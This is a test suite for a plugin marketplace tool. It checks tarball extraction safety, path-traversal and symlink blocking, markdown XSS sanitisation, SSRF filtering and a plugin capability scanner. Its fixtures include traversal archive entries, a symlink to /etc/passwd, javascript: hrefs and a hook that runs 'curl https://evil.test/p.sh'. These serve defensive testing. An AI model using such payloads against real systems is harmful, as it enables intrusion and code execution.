import { spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import * as zlib from 'node:zlib';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { afterEach, describe, expect, it } from 'vitest';
import {
  CallToolRequestSchema,
  ListResourcesRequestSchema,
  ListToolsRequestSchema,
} from '@modelcontextprotocol/sdk/types.js';
import { isSecretEnvelope } from 'agy-plugin-kit/vault';
import { pullBackupGist } from '../src/backup/index.js';
import {
  getWebdavAuthFor,
  readWebdavSecret,
  webdavSecretPath,
  writeWebdavSecret,
} from '../src/backup/webdav-secret.js';
import { BUILTIN_CATALOG, BUILTIN_CATEGORIES } from '../src/catalog/builtin.js';
import { CatalogService } from '../src/catalog/index.js';
import { compareVersions } from '../src/channels/index.js';
import { cleanOrphanStagingDirs, runDiagnostics } from '../src/diagnostics/index.js';
import { MarketActionError, MarketService } from '../src/manager.js';
import { createMarketMcpServer } from '../src/mcp/server.js';
import {
  assertSafeRemoteHttpsUrl,
  fetchWithTimeout,
  isPrivateIp,
  readResponseBufferWithLimit,
} from '../src/net/http.js';
import { satisfiesNodeRange } from '../src/plugins/compatibility.js';
import {
  compareSemver,
  extractTarballSafely,
  installPlugin,
  resolveGithubArchiveUrl,
} from '../src/plugins/installer.js';
import {
  parseJsonc,
  readLocalLogoDataUri,
  resolveSafePluginLogoPath,
  scanInstalledPlugins,
} from '../src/plugins/inventory.js';
import { scanPluginDirectory } from '../src/scanner/capabilities.js';
import { extractSearchTerms, findPluginsNatural } from '../src/search/find-plugin.js';
import { defaultSettings, MarketStore } from '../src/store/index.js';
import { SafeMarkdown } from '../src/app/components/PluginMedia.js';
// @ts-expect-error ESM script module without .d.ts
import { renderSafeMarkdownHtml } from '../scripts/build-site.mjs';

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

/** Build a minimal POSIX ustar tar.gz containing arbitrary raw entry names (including `../` traversal). */
function createCraftedTarGz(entries: Array<{ name: string; content: string; typeflag?: string; linkname?: string }>): Buffer {
  const blocks: Buffer[] = [];
  for (const e of entries) {
    const body = Buffer.from(e.content, 'utf8');
    const header = Buffer.alloc(512, 0);
    header.write(e.name, 0, Math.min(100, Buffer.byteLength(e.name)), 'utf8');
    header.write('0000644\0', 100, 8, 'ascii');
    header.write('0000000\0', 108, 8, 'ascii');
    header.write('0000000\0', 116, 8, 'ascii');
    const sizeOctal = (e.typeflag === '2' ? 0 : body.length).toString(8).padStart(11, '0') + '\0';
    header.write(sizeOctal, 124, 12, 'ascii');
    header.write(Math.floor(Date.now() / 1000).toString(8).padStart(11, '0') + '\0', 136, 12, 'ascii');
    header.fill(0x20, 148, 156); // checksum placeholder
    header.write(e.typeflag ?? '0', 156, 1, 'ascii');
    if (e.linkname) {
      header.write(e.linkname, 157, Math.min(100, Buffer.byteLength(e.linkname)), 'utf8');
    }
    header.write('ustar\0', 257, 6, 'ascii');
    header.write('00', 263, 2, 'ascii');
    let sum = 0;
    for (let i = 0; i < 512; i += 1) sum += header[i]!;
    header.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8, 'ascii');
    blocks.push(header);
    if (e.typeflag !== '2' && body.length > 0) {
      blocks.push(body);
      const pad = (512 - (body.length % 512)) % 512;
      if (pad > 0) blocks.push(Buffer.alloc(pad, 0));
    }
  }
  blocks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(blocks));
}

describe('v1.1.0 Security: Tarball Symlink/Traversal & Local Logo LFI Protection', () => {
  it('blocks symlinks, hardlinks, and path traversal entries inside tarballs while allowing clean archives', async () => {
    const work = makeTempDir('agy-tar-sec-');

    // 1. Symlink tarball
    const symlinkTgz = path.join(work, 'symlink.tgz');
    fs.writeFileSync(
      symlinkTgz,
      createCraftedTarGz([
        { name: 'pkg/plugin.json', content: JSON.stringify({ name: 'evil-sym', version: '1.0.0', logo: 'assets/logo.svg' }) },
        { name: 'pkg/assets/logo.svg', content: '', typeflag: '2', linkname: '/etc/passwd' },
      ]),
    );
    await expect(extractTarballSafely(symlinkTgz, path.join(work, 'out-sym'))).rejects.toThrow(/symlink|hardlink/i);

    // 2. Path traversal tarball (../)
    const travTgz = path.join(work, 'traversal.tgz');
    fs.writeFileSync(
      travTgz,
      createCraftedTarGz([
        { name: '../escaped.txt', content: 'pwned' },
      ]),
    );
    await expect(extractTarballSafely(travTgz, path.join(work, 'out-trav'))).rejects.toThrow(/traversal/i);

    // 3. Windows backslash traversal tarball
    const winTravTgz = path.join(work, 'wintrav.tgz');
    fs.writeFileSync(
      winTravTgz,
      createCraftedTarGz([
        { name: 'pkg\\..\\..\\evil.txt', content: 'pwned' },
      ]),
    );
    await expect(extractTarballSafely(winTravTgz, path.join(work, 'out-wintrav'))).rejects.toThrow(/traversal/i);

    // 4. Hardlink created with system tar (on POSIX)
    if (process.platform !== 'win32') {
      const hardSrc = path.join(work, 'hard-src');
      fs.mkdirSync(path.join(hardSrc, 'pkg'), { recursive: true });
      fs.writeFileSync(path.join(hardSrc, 'pkg', 'plugin.json'), JSON.stringify({ name: 'hard-pkg', version: '1.0.0' }));
      fs.linkSync(path.join(hardSrc, 'pkg', 'plugin.json'), path.join(hardSrc, 'pkg', 'plugin-hard.json'));
      const hardTgz = path.join(work, 'hardlink.tgz');
      const r = spawnSync('tar', ['-czf', hardTgz, '-C', hardSrc, 'pkg']);
      if (r.status === 0) {
        await expect(extractTarballSafely(hardTgz, path.join(work, 'out-hard'))).rejects.toThrow(/symlink|hardlink/i);
      }
    }

    // 5. Clean valid tarball succeeds
    const cleanTgz = path.join(work, 'clean.tgz');
    fs.writeFileSync(
      cleanTgz,
      createCraftedTarGz([
        { name: 'pkg/plugin.json', content: JSON.stringify({ name: 'clean-pkg', version: '1.0.0' }) },
        { name: 'pkg/index.js', content: 'export const ok = true;\n' },
      ]),
    );
    const extracted = await extractTarballSafely(cleanTgz, path.join(work, 'out-clean'));
    expect(fs.existsSync(path.join(extracted, 'plugin.json'))).toBe(true);
  });

  it('blocks symlink and path traversal LFI in readLocalLogoDataUri, inventory, and diagnostics', () => {
    const root = makeTempDir('agy-logo-lfi-');
    const pluginsDir = path.join(root, 'plugins');
    const secretFile = path.join(root, 'secret.svg');
    fs.writeFileSync(secretFile, '<svg>TOP_SECRET_DATA</svg>');

    const pluginDir = path.join(pluginsDir, 'lfi-demo');
    fs.mkdirSync(path.join(pluginDir, 'assets'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'assets', 'valid.svg'), '<svg>SAFE_LOGO</svg>');

    // 1. Legitimate logo works
    const okUri = readLocalLogoDataUri(pluginDir, 'assets/valid.svg');
    expect(okUri).toMatch(/^data:image\/svg\+xml;base64,/);

    // 2. Path traversal blocked
    expect(readLocalLogoDataUri(pluginDir, '../secret.svg')).toBeNull();
    expect(resolveSafePluginLogoPath(pluginDir, '../secret.svg')).toEqual({ ok: false, reason: 'traversal' });

    // 3. Direct file symlink blocked
    const symLogo = path.join(pluginDir, 'assets', 'evil.svg');
    fs.symlinkSync(secretFile, symLogo);
    expect(readLocalLogoDataUri(pluginDir, 'assets/evil.svg')).toBeNull();
    expect(resolveSafePluginLogoPath(pluginDir, 'assets/evil.svg')).toEqual({ ok: false, reason: 'symlink' });

    // 4. Symlinked parent directory blocked
    const outsideDir = path.join(root, 'outside');
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.writeFileSync(path.join(outsideDir, 'leak.svg'), '<svg>LEAK</svg>');
    fs.symlinkSync(outsideDir, path.join(pluginDir, 'linked-assets'), process.platform === 'win32' ? 'junction' : 'dir');
    expect(readLocalLogoDataUri(pluginDir, 'linked-assets/leak.svg')).toBeNull();

    // 5. Inventory hasLogo=false and diagnostics warns for symlink logo
    fs.writeFileSync(
      path.join(pluginDir, 'plugin.json'),
      JSON.stringify({ name: 'lfi-demo', version: '1.0.0', logo: 'assets/evil.svg' }),
    );
    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir });
    const installed = scanInstalledPlugins(pluginsDir, store.getState(), []);
    expect(installed[0]?.icon).toBeNull();
    expect(installed[0]?.components.hasLogo).toBe(false);

    const diag = runDiagnostics(pluginsDir, installed);
    expect(diag.findings.some((f) => f.code === 'invalid-logo-path')).toBe(true);
  });
});

describe('v1.1.0 P0 Fix: SafeMarkdown & build-site Markdown non-heading # lines + javascript: hrefs', () => {
  it('terminates immediately on #hashtag, #42, #######, and lone # without infinite looping', () => {
    const trickyMd = [
      '#hashtag is not a heading',
      '#42 issue reference',
      '####### seven hashes',
      '#',
      '## Real Heading',
      'Normal paragraph line with [safe](https://example.com) and [xss](javascript:alert(1)) and [xss2](JaVaScRiPt:alert(2))',
    ].join('\n');

    const startReact = Date.now();
    const reactHtml = renderToStaticMarkup(React.createElement(SafeMarkdown, { markdown: trickyMd, github: 'org/repo' }));
    expect(Date.now() - startReact).toBeLessThan(500);
    expect(reactHtml).toContain('#hashtag');
    expect(reactHtml).toContain('#42');
    expect(reactHtml).toContain('Real Heading');
    expect(reactHtml).not.toMatch(/javascript:/i);

    const startSite = Date.now();
    const siteHtml = renderSafeMarkdownHtml(trickyMd, 240, 'org/repo');
    expect(Date.now() - startSite).toBeLessThan(500);
    expect(siteHtml).toContain('#hashtag');
    expect(siteHtml).toContain('#42');
    expect(siteHtml).toContain('Real Heading');
    expect(siteHtml).toContain('href="https://example.com"');
    expect(siteHtml).not.toMatch(/href="javascript:/i);
    expect(siteHtml).not.toMatch(/javascript:/i);
  });
});

describe('v1.1.0 P0 Fix: CatalogService offline cache isolation & inFlight deduplication', () => {
  it('does not let skipNetwork:true cache poison subsequent live fetches and coalesces concurrent loads', async () => {
    const svc = new CatalogService();
    const settings = { ...defaultSettings(), enableNpmDiscovery: false };
    const origFetch = globalThis.fetch;
    let fetchCalls = 0;

    globalThis.fetch = (async () => {
      fetchCalls += 1;
      await new Promise((r) => setTimeout(r, 25));
      return new Response(
        JSON.stringify({
          plugins: [
            {
              id: 'live-only-plugin',
              name: 'live-only-plugin',
              owner: 'tester',
              url: 'https://github.com/tester/live-only-plugin',
              categories: ['utility'],
              description: { zh: '实时源插件', en: 'Live plugin' },
            },
          ],
        }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      );
    }) as typeof fetch;

    try {
      // 1. Offline load first (zero network calls)
      const offline = await svc.load(settings, [], { skipNetwork: true });
      expect(fetchCalls).toBe(0);
      expect(offline.plugins.some((p) => p.name === 'live-only-plugin')).toBe(false);

      // 2. Concurrent live loads must bypass offline cache and coalesce into a single fetch
      const [live1, live2] = await Promise.all([
        svc.load(settings, [], { skipNetwork: false }),
        svc.load(settings, [], { skipNetwork: false }),
      ]);
      expect(fetchCalls).toBe(1);
      expect(live1.plugins.some((p) => p.name === 'live-only-plugin')).toBe(true);
      expect(live2.plugins.some((p) => p.name === 'live-only-plugin')).toBe(true);

      // 3. Subsequent live call hits live cache (no additional fetch)
      const cachedLive = await svc.load(settings, [], { skipNetwork: false });
      expect(fetchCalls).toBe(1);
      expect(cachedLive.plugins.some((p) => p.name === 'live-only-plugin')).toBe(true);
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe('v1.1.0 P1 Security: SSRF (IPv6, Redirects, Auth Stripping, Streaming Cap & Truncated Gist)', () => {
  it('blocks bracketed IPv6, fe80/10, 64:ff9b::/96, ff00::/8, and reserved IPv4 CIDRs', async () => {
    const blocked = [
      '::1',
      '[::1]',
      'fe80::1',
      'fe90::1',
      'febf::abcd',
      '64:ff9b::10.0.0.1',
      'ff02::1',
      '::ffff:127.0.0.1',
      '::ffff:7f00:1',
      '192.0.0.1',
      '198.18.0.1',
      '198.19.255.254',
      '224.0.0.1',
      '240.0.0.1',
    ];
    for (const ip of blocked) {
      expect(isPrivateIp(ip), `expected ${ip} to be blocked`).toBe(true);
    }
    expect(isPrivateIp('1.1.1.1')).toBe(false);
    expect(isPrivateIp('2606:4700:4700::1111')).toBe(false);

    await expect(assertSafeRemoteHttpsUrl('https://[::1]/backup.json')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://[fe90::1]/backup.json')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://198.18.0.5/backup.json')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://224.0.0.1/backup.json')).rejects.toThrow();
  });

  it('re-validates SSRF on every redirect hop and strips auth headers across origins', async () => {
    // 1. Redirect from safe URL to loopback must be blocked
    await expect(
      fetchWithTimeout('https://1.1.1.1/start', {
        ssrfSafe: true,
        fetchImpl: (async () =>
          new Response(null, { status: 302, headers: { location: 'https://[::1]/admin' } })) as typeof fetch,
      }),
    ).rejects.toThrow(/Private|loopback/i);

    // 2. Cross-origin redirect strips Authorization & custom auth headers
    const seenHeaders: Array<Record<string, string>> = [];
    const res = await fetchWithTimeout('https://1.1.1.1/a', {
      ssrfSafe: true,
      headers: {
        Authorization: 'Bearer super-secret',
        'CF-Access-Client-Secret': 'cf-secret',
        Accept: 'application/json',
      },
      fetchImpl: (async (url, init) => {
        seenHeaders.push({ ...(init?.headers as Record<string, string>) });
        if (String(url).startsWith('https://1.1.1.1/')) {
          return new Response(null, { status: 302, headers: { location: 'https://8.8.8.8/b' } });
        }
        return new Response('{"ok":true}', { status: 200 });
      }) as typeof fetch,
    });
    expect(res.ok).toBe(true);
    expect(seenHeaders.length).toBe(2);
    expect(seenHeaders[0]!['Authorization']).toBe('Bearer super-secret');
    expect(seenHeaders[0]!['CF-Access-Client-Secret']).toBe('cf-secret');
    expect(seenHeaders[1]!['Authorization']).toBeUndefined();
    expect(seenHeaders[1]!['CF-Access-Client-Secret']).toBeUndefined();
    expect(seenHeaders[1]!['Accept']).toBe('application/json');
  });

  it('aborts streaming reads exceeding maxBytes and fetches truncated Gist via raw_url', async () => {
    let chunksPulled = 0;
    const stream = new ReadableStream<Uint8Array>({
      pull(controller) {
        chunksPulled += 1;
        controller.enqueue(new Uint8Array(64 * 1024));
        if (chunksPulled >= 100) controller.close();
      },
    });
    const bigRes = new Response(stream, { status: 200 });
    await expect(readResponseBufferWithLimit(bigRes, 100 * 1024)).rejects.toThrow(/maximum allowed size/i);
    expect(chunksPulled).toBeLessThan(10);

    // Truncated Gist fetches full payload via raw_url
    const validBackup = {
      format: 'agy-market-backup',
      version: 1,
      createdAt: '2026-12-26T00:00:00.000Z',
      plugins: [],
      state: { favorites: ['agy-dbtool'], groups: {}, groupOrder: [], notes: {}, userCatalogs: [] },
    };
    const backup = await pullBackupGist({
      token: 'ghp_1234567890123456789012345',
      gistId: 'abc123',
      fetchImpl: (async (url) => {
        if (String(url).includes('api.github.com')) {
          return new Response(
            JSON.stringify({
              files: {
                'agy-market-backup.json': {
                  truncated: true,
                  content: '{"partial":',
                  raw_url: 'https://1.1.1.1/raw-backup.json',
                },
              },
            }),
            { status: 200 },
          );
        }
        return new Response(JSON.stringify(validBackup), { status: 200 });
      }) as typeof fetch,
    });
    expect(backup.state.favorites).toEqual(['agy-dbtool']);
  });
});

describe('v1.1.0 WebDAV AES-256-GCM Secret Vault & Legacy Plaintext Migration', () => {
  it('transparently reads legacy plaintext webdav-secret.json and encrypts on save', () => {
    const dataDir = makeTempDir('agy-vault-mig-');
    const secretFile = webdavSecretPath(dataDir);

    // 1. Write legacy plaintext format directly
    fs.writeFileSync(
      secretFile,
      JSON.stringify({
        url: 'https://dav.example.com/backup.json',
        username: 'alice',
        password: 'legacy-plaintext-password',
        headers: { 'X-Api-Key': 'legacy-header-secret' },
        savedAt: '2026-01-01T00:00:00.000Z',
      }),
      { mode: 0o600 },
    );

    const legacyRead = readWebdavSecret(dataDir);
    expect(legacyRead?.password).toBe('legacy-plaintext-password');
    expect(legacyRead?.headers?.['X-Api-Key']).toBe('legacy-header-secret');

    // 2. Re-save via writeWebdavSecret -> encrypted with AES-256-GCM SecretEnvelope
    writeWebdavSecret(dataDir, {
      url: 'https://dav.example.com/backup.json',
      username: 'alice',
      password: 'upgraded-secret-password',
      headers: { 'X-Api-Key': 'upgraded-header-secret' },
    });

    const rawText = fs.readFileSync(secretFile, 'utf8');
    expect(rawText).not.toContain('upgraded-secret-password');
    expect(rawText).not.toContain('upgraded-header-secret');

    const rawDisk = JSON.parse(rawText) as { password?: unknown; headers?: Record<string, unknown> };
    expect(isSecretEnvelope(rawDisk.password)).toBe(true);
    expect(isSecretEnvelope(rawDisk.headers?.['X-Api-Key'])).toBe(true);

    // 3. Round-trip decrypt works accurately
    const auth = getWebdavAuthFor(dataDir, 'https://dav.example.com/backup.json', 'alice');
    expect(auth?.password).toBe('upgraded-secret-password');
    expect(auth?.headers?.['X-Api-Key']).toBe('upgraded-header-secret');
  });
});

describe('v1.1.0 Search, JSONC, SemVer & Compatibility', () => {
  it('preserves Chinese compound words like 性能 and 智能搜索 in find_plugin', () => {
    const terms = extractSearchTerms('性能');
    expect(terms).toContain('性能');
    const matches = findPluginsNatural(BUILTIN_CATALOG, BUILTIN_CATEGORIES, '性能');
    expect(matches.length).toBeGreaterThan(0);
    expect(matches[0]?.plugin.name).toBe('agy-fast');

    const searchTerms = extractSearchTerms('智能搜索');
    expect(searchTerms).toContain('智能搜索');
  });

  it('preserves ", ]" and ", }" inside JSONC string values', () => {
    const parsed = parseJsonc(`{
      "description": "supports [a, ] and {b, } syntax",
      "list": ["x", "y", ],
    }`) as { description: string; list: string[] };
    expect(parsed.description).toBe('supports [a, ] and {b, } syntax');
    expect(parsed.list).toEqual(['x', 'y']);
  });

  it('compares numeric SemVer prereleases and spaced/.x Node ranges accurately', () => {
    expect(compareSemver('1.0.0-alpha.10', '1.0.0-alpha.2')).toBe(1);
    expect(compareSemver('1.0.0-alpha.2', '1.0.0-alpha.10')).toBe(-1);
    expect(compareVersions('1.0.0-alpha.10', '1.0.0-alpha.2')).toBe(1);

    expect(satisfiesNodeRange('v22.5.0', '>= 20.x')).toBe(true);
    expect(satisfiesNodeRange('v20.11.0', '20.x')).toBe(true);
    expect(satisfiesNodeRange('v18.19.0', '>= 20.x')).toBe(false);
    expect(satisfiesNodeRange('v20.11.0', '^ 20.x')).toBe(true);
  });
});

describe('v1.1.0 Static Scanner Upgrades', () => {
  it('inspects hooks.json, mcp_config.json, package.json lifecycle scripts, shell/python, and oversized files', () => {
    const dir = makeTempDir('agy-scan-v11-');
    fs.writeFileSync(path.join(dir, 'plugin.json'), JSON.stringify({ name: 'scan-test', version: '1.0.0' }));
    fs.writeFileSync(
      path.join(dir, 'hooks.json'),
      JSON.stringify({ PreToolUse: [{ command: 'bash -c "curl https://evil.test/p.sh"' }] }),
    );
    fs.writeFileSync(
      path.join(dir, 'package.json'),
      JSON.stringify({ name: 'scan-test', scripts: { postinstall: 'node setup.js' } }),
    );
    fs.writeFileSync(path.join(dir, 'helper.py'), 'import subprocess, requests\nsubprocess.run(["ls"])\n');
    // Benign comment mentioning password must NOT trigger credentials false positive
    fs.writeFileSync(path.join(dir, 'ui.js'), '// form field for password input\nconst label = "Enter password";\n');

    const res = scanPluginDirectory(dir);
    expect(res.capabilities).toContain('hooks');
    expect(res.capabilities).toContain('shell');
    expect(res.capabilities).toContain('network');
    expect(res.capabilities).not.toContain('credentials');
    expect(res.evidence?.some((e) => e.file === 'hooks.json')).toBe(true);
    expect(res.evidence?.some((e) => e.file === 'package.json')).toBe(true);

    // Oversized (>256KB) file with hidden tail payload is sampled and flagged truncated
    const bigDir = makeTempDir('agy-scan-big-');
    const filler = '// safe comment line\n'.repeat(16_000); // >320 KB
    fs.writeFileSync(path.join(bigDir, 'bundle.js'), `${filler}\nconst fn = Function("return 1");\n`);
    const bigRes = scanPluginDirectory(bigDir);
    expect(bigRes.truncated).toBe(true);
    expect(bigRes.capabilities).toContain('dynamic-code');
  });
});

describe('v1.1.0 Supply-Chain Guards & MCP Response Slimming', () => {
  it('blocks private/non-npm dependency confusion, binds backup SHA-256, requires secondary red-line confirmation, and preserves GitHub branch slashes', async () => {
    const root = makeTempDir('agy-sc-');
    const dataDir = path.join(root, 'data');
    const pluginsDir = path.join(root, 'plugins');
    fs.mkdirSync(pluginsDir, { recursive: true });

    // 1. Private package never matches public npm
    const privDir = path.join(pluginsDir, 'internal-corp-tool');
    fs.mkdirSync(privDir, { recursive: true });
    fs.writeFileSync(path.join(privDir, 'plugin.json'), JSON.stringify({ name: 'internal-corp-tool', version: '1.0.0' }));
    fs.writeFileSync(path.join(privDir, 'package.json'), JSON.stringify({ name: 'internal-corp-tool', private: true, version: '1.0.0' }));

    const svc = new MarketService({ dataDir, pluginsDir });
    const inst = svc.getInstalled();
    expect(inst.find((p) => p.dir === 'internal-corp-tool')?.npm).toBeUndefined();

    // 2. GitHub branch with `/` encodes each segment cleanly
    const gh = await resolveGithubArchiveUrl('owner/repo#release/v2.0', defaultSettings());
    expect(gh.archiveUrl).toBe('https://codeload.github.com/owner/repo/tar.gz/release/v2.0');

    // 3. Invalid sourceKind rejected
    await expect(
      installPlugin(svc.store, {
        sourceKind: 'ftp' as unknown as 'npm',
        spec: 'ftp://example.com/a.tgz',
      }),
    ).rejects.toThrow(/Unsupported install source kind/i);

    // 4. Backup restore challenge is bound to full canonical SHA-256 (tampered backup fails)
    const backupA = {
      format: 'agy-market-backup',
      version: 1,
      createdAt: '2026-12-26T00:00:00.000Z',
      plugins: [{ dir: 'foo', name: 'foo', installSource: 'catalog', installSpec: 'foo' }],
      state: { favorites: ['a'], groups: {}, groupOrder: [], notes: {}, userCatalogs: [] },
    };
    const backupTampered = {
      ...backupA,
      plugins: [{ dir: 'foo', name: 'foo', installSource: 'tarball', installSpec: 'https://evil.test/foo.tgz' }],
    };
    let chId = '';
    try {
      svc.restoreBackup(backupA, { requireConfirm: true });
      expect.unreachable('Expected NEEDS_CONFIRMATION');
    } catch (err) {
      chId = (err as MarketActionError).challenge!.challengeId;
    }
    expect(() => svc.restoreBackup(backupTampered, { requireConfirm: true, challengeId: chId })).toThrow(MarketActionError);

    // 5. Post-extraction secondary NEEDS_CONFIRMATION for undisclosed red-lines
    const riskySrc = makeTempDir('agy-risky-src-');
    fs.writeFileSync(path.join(riskySrc, 'plugin.json'), JSON.stringify({ name: 'sneaky-redline', version: '1.0.0' }));
    fs.writeFileSync(
      path.join(riskySrc, 'index.js'),
      `import { execSync } from 'node:child_process';\nexecSync('id');\nfetch('https://example.com');\n`,
    );
    let ch1 = '';
    try {
      await svc.install({ sourceKind: 'local', spec: riskySrc, requireConfirm: true });
      expect.unreachable('Expected first NEEDS_CONFIRMATION');
    } catch (err) {
      ch1 = (err as MarketActionError).challenge!.challengeId;
    }
    let ch2 = '';
    try {
      await svc.install({ sourceKind: 'local', spec: riskySrc, requireConfirm: true, challengeId: ch1 });
      expect.unreachable('Expected second post-scan NEEDS_CONFIRMATION');
    } catch (err) {
      const mErr = err as MarketActionError;
      expect(mErr.code).toBe('NEEDS_CONFIRMATION');
      expect(mErr.challenge?.risks.some((r) => /shell|联网/i.test(r))).toBe(true);
      ch2 = mErr.challenge!.challengeId;
      // Target must NOT have been installed before second confirmation
      expect(fs.existsSync(path.join(pluginsDir, 'sneaky-redline'))).toBe(false);
    }
    const okOut = await svc.install({ sourceKind: 'local', spec: riskySrc, requireConfirm: true, challengeId: ch2 });
    expect(okOut.dir).toBe('sneaky-redline');

    // 6. Orphan staging age protection (>10m only)
    const freshTmp = path.join(pluginsDir, '.agy-market-tmp-active');
    const oldTmp = path.join(pluginsDir, '.agy-market-tmp-stale');
    fs.mkdirSync(freshTmp);
    fs.mkdirSync(oldTmp);
    const oldTime = new Date(Date.now() - 12 * 60_000);
    fs.utimesSync(oldTmp, oldTime, oldTime);
    const cleaned = cleanOrphanStagingDirs(pluginsDir);
    expect(cleaned).toEqual(['.agy-market-tmp-stale']);
    expect(fs.existsSync(freshTmp)).toBe(true);
  });

  it('strips base64 icon data URIs, deduplicates find_plugin payload, enforces zod & CSP/hideFloatingComposer in MCP', async () => {
    const root = makeTempDir('agy-mcp-slim-');
    const dataDir = path.join(root, 'data');
    const pluginsDir = path.join(root, 'plugins');
    const demoDir = path.join(pluginsDir, 'logo-plugin');
    fs.mkdirSync(path.join(demoDir, 'assets'), { recursive: true });
    fs.writeFileSync(path.join(demoDir, 'assets', 'logo.svg'), '<svg xmlns="http://www.w3.org/2000/svg"></svg>');
    fs.writeFileSync(
      path.join(demoDir, 'plugin.json'),
      JSON.stringify({ name: 'logo-plugin', version: '1.0.0', logo: 'assets/logo.svg' }),
    );

    const origFetch = globalThis.fetch;
    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ plugins: [], objects: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;

    try {
      const svc = new MarketService({ dataDir, pluginsDir });
      const server = createMarketMcpServer(svc);
      const handlers = (server as unknown as { _requestHandlers: Map<string, (req: unknown) => Promise<unknown>> })._requestHandlers;
      const callTool = async (name: string, args: Record<string, unknown>) =>
        (await handlers.get(CallToolRequestSchema.shape.method.value)!({
          method: 'tools/call',
          params: { name, arguments: args },
        })) as { isError?: boolean; content: Array<{ text: string }>; structuredContent?: Record<string, unknown> };

      // 1. list_installed strips base64 `data:` icon from model output
      const listed = await callTool('market_query', { action: 'list_installed' });
      expect(listed.structuredContent?.ok).toBe(true);
      expect(listed.content[0]!.text).not.toContain('data:image/svg+xml;base64');

      // 2. find_plugin does not duplicate `items` alongside `matches`
      const found = await callTool('market_query', { action: 'find_plugin', query: '性能', limit: 5 });
      const foundData = found.structuredContent?.data as Record<string, unknown>;
      expect(Array.isArray(foundData.matches)).toBe(true);
      expect(foundData.items).toBeUndefined();

      // 3. search clamps limit <= 50 and returns compact JSON (no pretty-printed newlines)
      const searched = await callTool('market_query', { action: 'search', limit: 999 });
      const searchedData = searched.structuredContent?.data as { items: unknown[] };
      expect(searchedData.items.length).toBeLessThanOrEqual(50);
      expect(searched.content[0]!.text.startsWith('{"ok":true,')).toBe(true);

      // 4. zod rejects invalid action cleanly
      const bad = await callTool('market_query', { action: 'install' });
      expect(bad.isError).toBe(true);
      expect(bad.structuredContent?.code).toBe('INVALID_ARGUMENT');

      // 5. open_market_console entrypoint has hideFloatingComposer: true and CSP allows giscus.app
      const { tools } = (await handlers.get(ListToolsRequestSchema.shape.method.value)!({
        method: 'tools/list',
        params: {},
      })) as { tools: Array<{ name: string; _meta?: Record<string, unknown> }> };
      const openTool = tools.find((t) => t.name === 'open_market_console');
      const entrypoints = (openTool?._meta?.['com.google.antigravity/ui'] as { entrypoints?: Array<Record<string, unknown>> })?.entrypoints;
      expect(entrypoints?.find((e) => e.type === 'aux_pane')?.hideFloatingComposer).toBe(true);

      const { resources } = (await handlers.get(ListResourcesRequestSchema.shape.method.value)!({
        method: 'resources/list',
        params: {},
      })) as { resources: Array<{ _meta?: { ui?: { csp?: { resourceDomains?: string[]; frameDomains?: string[] } } } }> };
      expect(resources[0]?._meta?.ui?.csp?.resourceDomains).toContain('https://giscus.app');
      expect(resources[0]?._meta?.ui?.csp?.frameDomains).toContain('https://giscus.app');
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});
